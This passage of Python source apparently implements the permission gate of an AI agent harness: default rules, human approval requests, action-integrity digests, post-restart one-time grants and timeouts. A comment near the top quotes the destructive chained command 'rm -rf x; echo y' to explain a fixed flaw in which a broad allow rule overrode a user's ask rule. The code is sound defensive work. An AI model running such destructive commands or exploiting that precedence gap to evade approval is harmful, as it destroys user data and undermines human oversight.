            # `ask` rule still covers a chain: skipping it let a broad allow
            # (`*`) win for `rm -rf x; echo y` over the user's `rm *` -> ask.
            if rule["decision"] == "allow" and _rule_widens_compound_bash(
                tool, pattern_input or "", rule_pattern
            ):
                continue
            key = _rank(rule_tool, rule_pattern, rule["scope"], rule.get("updated_at"))
            if best_key is None or key > best_key:
                best_key = key
                best = rule
        return best["decision"] if best else "ask"

    def seed_defaults(self, *, force: bool = False) -> None:
        """Insert fresh defaults, additive upgrades, or a forced reset."""
        seeded = bool(self._get_setting("perm_seeded", None))
        try:
            seeded_version = int(
                self._get_setting("perm_seed_version", None) or (1 if seeded else 0)
            )
        except (TypeError, ValueError):
            seeded_version = 1 if seeded else 0
        # A missing seed marker is not proof that no legacy defaults exist.
        # Rules are committed before the marker, so a crash in that deliberate
        # recovery window leaves a complete, markerless default set behind.
        # Apply every security replacement in that case while the current
        # defaults are inserted: on a fresh database the replacements are
        # no-ops, while a stranded legacy allow is still revoked.
        replacement_start = 1 if not seeded else seeded_version + 1
        replacements = tuple(
            replacement
            for version in range(
                replacement_start, _DEFAULT_PERMISSION_RULE_VERSION + 1
            )
            for replacement in _DEFAULT_PERMISSION_RULE_REPLACEMENTS.get(version, ())
        )
        if force or not seeded:
            rules = DEFAULT_PERMISSION_RULES
        else:
            rules = tuple(
                rule
                for version in range(
                    seeded_version + 1, _DEFAULT_PERMISSION_RULE_VERSION + 1
                )
                for rule in _DEFAULT_PERMISSION_RULE_ADDITIONS.get(version, ())
            )
            if not rules and not replacements:
                return
        now = self._clock_ms()
        with self._lock:
            for tool, pattern, decision in rules:
                row = self._connection.execute(
                    "SELECT rule_id, decision FROM permission_rules "
                    "WHERE scope='global' AND scope_id='' AND tool=? AND pattern=?",
                    (tool, pattern),
                ).fetchone()
                if row is not None:
                    if force and row["decision"] != decision:
                        self._connection.execute(
                            "UPDATE permission_rules SET decision=?, updated_at=? "
                            "WHERE rule_id=?",
                            (decision, now, row["rule_id"]),
                        )
                    continue
                self._connection.execute(
                    "INSERT INTO permission_rules(rule_id,scope,scope_id,tool,"
                    "pattern,decision,created_at,updated_at) VALUES(?,?,?,?,?,?,?,?)",
                    (
                        f"perm_{uuid.uuid4().hex[:12]}",
                        "global",
                        "",
                        tool,
                        pattern,
                        decision,
                        now,
                        now,
                    ),
                )
            for tool, pattern, previous, decision in replacements:
                self._connection.execute(
                    "UPDATE permission_rules SET decision=?, updated_at=? "
                    "WHERE scope='global' AND scope_id='' AND tool=? "
                    "AND pattern=? AND decision=?",
                    (decision, now, tool, pattern, previous),
                )
            self._connection.commit()
        self._set_setting("perm_seeded", "1")
        self._set_setting("perm_seed_version", str(_DEFAULT_PERMISSION_RULE_VERSION))

    # --- durable per-action approval requests --------------------------
    def create_request(
        self,
        *,
        decision_id: str,
        tool: str,
        target: str = "",
        root_frame_id: str | None = None,
        frame_id: str | None = None,
        project_id: str | None = None,
        action_group_id: str | None = None,
        action_id: str | None = None,
        tool_call_id: str | None = None,
        side_effect_class: str | None = None,
        resource_keys: list[str] | tuple[str, ...] | None = None,
        payload: dict | None = None,
        dangerous: bool = False,
        canonical_arguments: Any = _MISSING,
        expires_at: int | None = None,
        created_at: int | None = None,
    ) -> dict:
        """Append one immutable pending approval identity.

        When the caller supplies an ``action_group_id``, the durable request
        and its ``permission_pending`` ledger event are published in the same
        SQLite transaction.  Approval therefore cannot become visible without
        also being attributable to the exact canonical action that requested
        it.
        """
        if not decision_id or not tool:
            raise ValueError("decision_id and tool are required")
        if resource_keys is not None and (
            not isinstance(resource_keys, (list, tuple))
            or not all(isinstance(value, str) for value in resource_keys)
        ):
            raise TypeError("resource_keys must be a list or tuple of strings")
        if not isinstance(dangerous, bool):
            raise TypeError("dangerous must be a bool")
        now = self._clock_ms() if created_at is None else int(created_at)
        encoded = json.dumps(payload or {}, ensure_ascii=False, separators=(",", ":"))
        encoded_resources = json.dumps(
            list(resource_keys or ()), ensure_ascii=False, separators=(",", ":")
        )
        if canonical_arguments is _MISSING:
            arguments_sha256 = None
            action_digest = None
        else:
            arguments_sha256, action_digest = permission_action_digest(
                root_frame_id=root_frame_id,
                project_id=project_id,
                tool=tool,
                target=target or "",
                side_effect_class=side_effect_class,
                resource_keys=resource_keys,
                dangerous=dangerous,
                canonical_arguments=canonical_arguments,
            )
        with self._lock:
            try:
                self._connection.execute(
                    "INSERT INTO permission_requests("
                    "decision_id,root_frame_id,frame_id,project_id,"
                    "action_group_id,action_id,tool_call_id,tool,target,"
                    "side_effect_class,resource_keys,payload,dangerous,"
                    "canonical_arguments_sha256,action_digest,state,created_at,"
                    "expires_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?,?,?,"
                    "'pending',?,?)",
                    (
                        decision_id,
                        root_frame_id,
                        frame_id,
                        project_id,
                        action_group_id,
                        action_id,
                        tool_call_id,
                        tool,
                        target or "",
                        side_effect_class,
                        encoded_resources,
                        encoded,
                        int(dangerous),
                        arguments_sha256,
                        action_digest,
                        now,
                        expires_at,
                    ),
                )
                if action_group_id:
                    self._append_permission_event_locked(
                        group_id=action_group_id,
                        event_type="permission_pending",
                        decision_id=decision_id,
                        action_id=action_id,
                        tool_call_id=tool_call_id,
                        side_effect_class=side_effect_class,
                        resource_keys=list(resource_keys or ()),
                        result={
                            "decision_id": decision_id,
                            "state": "pending",
                            "tool": tool,
                            "target": target or "",
                        },
                        created_at=now,
                    )
            except Exception:
                self._connection.rollback()
                raise
            self._connection.commit()
            row = self._request_row_locked(decision_id)
        return self._normalize_request(row)

    def resolve_request(
        self,
        decision_id: str,
        *,
        state: str,
        scope: str | None = None,
        pattern: str | None = None,
        message: str | None = None,
        resolution_context: str | None = None,
        continuation_required: bool = False,
        expected_action_digest: str | None = None,
        resolved_at: int | None = None,
    ) -> dict:
        terminal = {"allowed", "denied", "timed_out", "cancelled"}
        if state not in terminal:
            raise ValueError(f"invalid terminal permission state: {state!r}")
        now = self._clock_ms() if resolved_at is None else int(resolved_at)
        with self._lock:
            try:
                self._connection.execute("BEGIN IMMEDIATE")
                row = self._request_row_locked(decision_id)
                if row["state"] != "pending":
                    current = self._normalize_request(row)
                    if current["state"] == state:
                        if state == "allowed":
                            self._assert_exact_action_envelope_locked(
                                row,
                                expected_action_digest=expected_action_digest,
                            )
                        self._connection.commit()
                        return current
                    raise RuntimeError(
                        f"permission request {decision_id!r} is already {row['state']}"
                    )
                if (
                    state == "allowed"
                    and row["expires_at"] is not None
                    and int(row["expires_at"]) <= now
                ):
                    state = "timed_out"
                    scope = "once"
                    pattern = None
                    message = "approval timed out"
                    resolution_context = "expired"
                    continuation_required = False
                elif state == "allowed":
                    try:
                        self._assert_exact_action_envelope_locked(
                            row,
                            expected_action_digest=expected_action_digest,
                        )
                    except RuntimeError:
                        state = "denied"
                        scope = "once"
                        pattern = None
                        message = "permission action failed integrity validation"
                        resolution_context = "integrity_failure"
                        continuation_required = False
                cursor = self._connection.execute(
                    "UPDATE permission_requests SET state=?,scope=?,pattern=?,"
                    "message=?,resolution_context=?,continuation_required=?,"
                    "resolved_at=? WHERE decision_id=? AND state='pending'",
                    (
                        state,
                        scope,
                        pattern,
                        message,
                        resolution_context,
                        int(bool(continuation_required)),
                        now,
                        decision_id,
                    ),
                )
                if cursor.rowcount != 1:
                    raise RuntimeError(f"permission request {decision_id!r} raced")
                if row["action_group_id"]:
                    try:
                        resources = json.loads(row["resource_keys"] or "[]")
                    except (TypeError, ValueError):
                        resources = []
                    self._append_permission_event_locked(
                        group_id=row["action_group_id"],
                        event_type="permission_resolved",
                        decision_id=decision_id,
                        action_id=row["action_id"],
                        tool_call_id=row["tool_call_id"],
                        side_effect_class=row["side_effect_class"],
                        resource_keys=(
                            resources if isinstance(resources, list) else []
                        ),
                        result={
                            "decision_id": decision_id,
                            "state": state,
                            "scope": scope,
                            "pattern": pattern,
                            "message": message,
                            "resolution_context": resolution_context,
                        },
                        created_at=now,
                    )
                self._connection.commit()
                row = self._request_row_locked(decision_id)
            except Exception:
                self._connection.rollback()
                raise
        return self._normalize_request(row)

    def consume_restart_once_grant(
        self,
        *,
        root_frame_id: str,
        tool: str,
        target: str = "",
        project_id: str | None = None,
        side_effect_class: str | None = None,
        resource_keys: list[str] | tuple[str, ...] | None = None,
        dangerous: bool = False,
        canonical_arguments: Any = _MISSING,
        consumed_at: int | None = None,
    ) -> dict | None:
        """Atomically consume one exact post-restart, ``once`` approval.

        A daemon restart destroys the blocked Python thread, so an approval can
        never resume that stack.  The safe replacement is a durable grant for
        one *fresh* action with the same conversation, tool and permission
        target.  It is intentionally narrower than a conversation rule and is
        consumed before the new handler runs.
        """

        if not root_frame_id or not tool or canonical_arguments is _MISSING:
            return None
        try:
            _, expected_action_digest = permission_action_digest(
                root_frame_id=root_frame_id,
                project_id=project_id,
                tool=tool,
                target=target or "",
                side_effect_class=side_effect_class,
                resource_keys=resource_keys,
                dangerous=dangerous,
                canonical_arguments=canonical_arguments,
            )
        except (TypeError, ValueError):
            return None
        now = self._clock_ms() if consumed_at is None else int(consumed_at)
        clauses = [
            "root_frame_id=?",
            "tool=?",
            "target=?",
            "action_digest=?",
            "state='allowed'",
            "scope='once'",
            "resolution_context='after_restart'",
            "continuation_required=1",
            "continuation_expires_at IS NOT NULL",
            "continuation_expires_at>?",
            "continuation_consumed_at IS NULL",
        ]
        params: list[Any] = [
            root_frame_id,
            tool,
            target or "",
            expected_action_digest,
            now,
        ]
        if project_id is not None:
            clauses.append("project_id=?")
            params.append(project_id)
        with self._lock:
            try:
                self._connection.execute("BEGIN IMMEDIATE")
                row = self._connection.execute(
                    "SELECT * FROM permission_requests WHERE "
                    + " AND ".join(clauses)
                    + " ORDER BY resolved_at,created_at,decision_id LIMIT 1",
                    params,
                ).fetchone()
                if row is None:
                    self._connection.commit()
                    return None
                try:
                    stored_action_digest = canonical_permission_action_digest(row)
                except ValueError:
                    self._connection.rollback()
                    return None
                if stored_action_digest != expected_action_digest:
                    self._connection.rollback()
                    return None
                decision_id = row["decision_id"]
                if row["action_group_id"] and self._admit_action_group is not None:
                    self._admit_action_group(
                        str(row["action_group_id"]),
                        "consume_restart_once_grant",
                    )
                cursor = self._connection.execute(
                    "UPDATE permission_requests SET continuation_consumed_at=? "
                    "WHERE decision_id=? AND continuation_consumed_at IS NULL "
                    "AND continuation_expires_at>?",
                    (now, decision_id, now),
                )
                if cursor.rowcount != 1:
                    self._connection.rollback()
                    return None
                self._connection.commit()
                resolved = self._request_row_locked(decision_id)
            except Exception:
                self._connection.rollback()
                raise
        return self._normalize_request(resolved)

    def activate_restart_continuation(
        self,
        decision_id: str,
        *,
        expires_at: int | None = None,
    ) -> dict:
        """Make a post-restart approval consumable after its ledger marker exists."""

        with self._lock:
            try:
                self._connection.execute("BEGIN IMMEDIATE")
                row = self._request_row_locked(decision_id)
                if (
                    row["state"] != "allowed"
                    or row["resolution_context"] != "after_restart"
                ):
                    raise RuntimeError(
                        f"permission request {decision_id!r} is not a restart approval"
                    )
                self._assert_exact_action_envelope_locked(row, require=True)
                if row["action_group_id"] and self._admit_action_group is not None:
                    self._admit_action_group(
                        str(row["action_group_id"]),
                        "activate_restart_continuation",
                    )
                if not row["continuation_required"]:
                    self._connection.execute(
                        "UPDATE permission_requests SET continuation_required=1,"
                        "continuation_expires_at=? "
                        "WHERE decision_id=? AND state='allowed' "
                        "AND resolution_context='after_restart'",
                        (expires_at, decision_id),
                    )
                self._connection.commit()
                row = self._request_row_locked(decision_id)
            except Exception:
                self._connection.rollback()
                raise
        return self._normalize_request(row)

    def get_request(self, decision_id: str) -> dict | None:
        with self._lock:
            row = self._connection.execute(
                "SELECT * FROM permission_requests WHERE decision_id=?",
                (decision_id,),
            ).fetchone()
        return self._normalize_request(row) if row is not None else None

    def request_action_digest(self, decision_id: str) -> str:
        with self._lock:
            row = self._request_row_locked(decision_id)
            return canonical_permission_action_digest(row)

    def timeout_expired_requests(self, *, now: int | None = None) -> int:
        """Read-time backstop: resolve pendings whose expires_at has passed.

        The live gate thread enforces the deadline while it blocks, but after a
        daemon restart that thread is gone and the row stays ``pending`` with a
        past ``expires_at``.  Route each through ``resolve_request`` (not a bulk
        UPDATE) so action-group-bound rows still emit their resolved event, and
        keep the ``WHERE state='pending'`` guard so the sweep races safely with
        any live gate thread.
        """

        now = self._clock_ms() if now is None else int(now)
        with self._lock:
            rows = self._connection.execute(
                "SELECT decision_id FROM permission_requests "
                "WHERE state='pending' AND expires_at IS NOT NULL "
                "AND expires_at<=?",
                (now,),
            ).fetchall()
        swept = 0
        for row in rows:
            try:
                self.resolve_request(
                    row["decision_id"],
                    state="timed_out",
                    scope="once",
                    message="approval timed out",
                    resolution_context="expired",
                    resolved_at=now,
                )
                swept += 1
            except (KeyError, RuntimeError):
                # Resolved concurrently by a live gate thread; that terminal
                # state stands.
                continue
        return swept

    def list_requests(
        self,
        *,
        root_frame_id: str | None = None,
        state: str | None = None,
    ) -> list[dict]:
        if state == "pending":
            self.timeout_expired_requests()
        clauses: list[str] = []
        params: list[Any] = []
        if root_frame_id is not None:
            clauses.append("root_frame_id=?")
            params.append(root_frame_id)
        if state is not None:
            clauses.append("state=?")
            params.append(state)
        where = " WHERE " + " AND ".join(clauses) if clauses else ""
        with self._lock:
            rows = self._connection.execute(
                "SELECT * FROM permission_requests"
                + where
                + " ORDER BY created_at,decision_id",
                params,
            ).fetchall()
        return [self._normalize_request(row) for row in rows]

    def _request_row_locked(self, decision_id: str):
        row = self._connection.execute(
            "SELECT * FROM permission_requests WHERE decision_id=?",
            (decision_id,),
        ).fetchone()
        if row is None:
            raise KeyError(f"unknown permission request {decision_id!r}")
        return row

    @staticmethod
    def _assert_exact_action_envelope_locked(
        row,
        *,
        expected_action_digest: str | None = None,
        require: bool = False,
    ) -> str | None:
        """Validate an immutable action before an allow-shaped transition."""

        arguments_sha256 = row["canonical_arguments_sha256"]
        stored_digest = row["action_digest"]
        if arguments_sha256 is None and stored_digest is None:
            if require or expected_action_digest is not None:
                raise RuntimeError("permission action envelope is missing")
            # Legacy, explicitly human-resolved requests predate exact action
            # hashes. They may still be denied or resolved by a user, but can
            # never become a restart continuation.
            return None
        try:
            current_digest = canonical_permission_action_digest(row)
        except ValueError as error:
            raise RuntimeError("permission action envelope is invalid") from error
        if (
            expected_action_digest is not None
            and current_digest != expected_action_digest
        ):
            raise RuntimeError("permission action digest changed before resolution")
        return current_digest

    @staticmethod
    def _normalize_request(row) -> dict:
        data = dict(row)
        try:
            payload = json.loads(data.get("payload") or "{}")
        except (TypeError, ValueError):
            payload = {}
        data["payload"] = payload if isinstance(payload, dict) else {}
        try:
            resource_keys = json.loads(data.get("resource_keys") or "[]")
        except (TypeError, ValueError):
            resource_keys = []
        data["resource_keys"] = resource_keys if isinstance(resource_keys, list) else []
        return data

    def _append_permission_event_locked(
        self,
        *,
        group_id: str,
        event_type: str,
        decision_id: str,
        action_id: str | None,
        tool_call_id: str | None,
        side_effect_class: str | None,
        resource_keys: list[str],
        result: dict,
        created_at: int,
    ) -> None:
        """Insert one ledger event inside the caller's open transaction."""

        if self._admit_action_group is not None:
            operation = f"event:{event_type}"
            if event_type == "permission_resolved":
                operation += f":{str(result.get('state') or '').lower()}"
            self._admit_action_group(group_id, operation)

        if (
            self._connection.execute(
                "SELECT 1 FROM action_groups WHERE group_id=?", (group_id,)
            ).fetchone()
            is None
        ):
            raise KeyError(f"unknown action group {group_id!r}")
        sequence = int(
            self._connection.execute(
                "SELECT COALESCE(MAX(sequence),-1)+1 AS n FROM action_events "
                "WHERE group_id=?",
                (group_id,),
            ).fetchone()["n"]
        )
        self._connection.execute(
            "INSERT INTO action_events("
            "event_id,group_id,sequence,type,action_id,tool_call_id,wire_id,"
            "canonical_arguments,raw_arguments,result,side_effect_class,"
            "resource_keys,created_at) VALUES(?,?,?,?,?,?,?,?,?,?,?,?,?)",
            (
                f"ae-{uuid.uuid4().hex[:16]}",
                group_id,
                sequence,
                event_type,
                action_id,
                tool_call_id,
                None,
                json.dumps(
                    {"decision_id": decision_id},
                    ensure_ascii=False,
                    separators=(",", ":"),
                ),
                None,
                json.dumps(result, ensure_ascii=False, separators=(",", ":")),
                side_effect_class,
                json.dumps(
                    list(resource_keys), ensure_ascii=False, separators=(",", ":")
                ),
                created_at,
            ),
        )


__all__ = [
    "bash_command_is_simple",
    "canonical_permission_action_digest",
    "DEFAULT_PERMISSION_RULES",
    "permission_action_digest",
    "keep_network_rules_report",
    "literal_permission_pattern",
    "NETWORK_RULES_REPORT_SETTING",
    "NetworkRuleRefused",
    "network_rule_refusal",
    "normalise_network_rules",
    "PermissionRuleRepository",
    "perm_match",
]
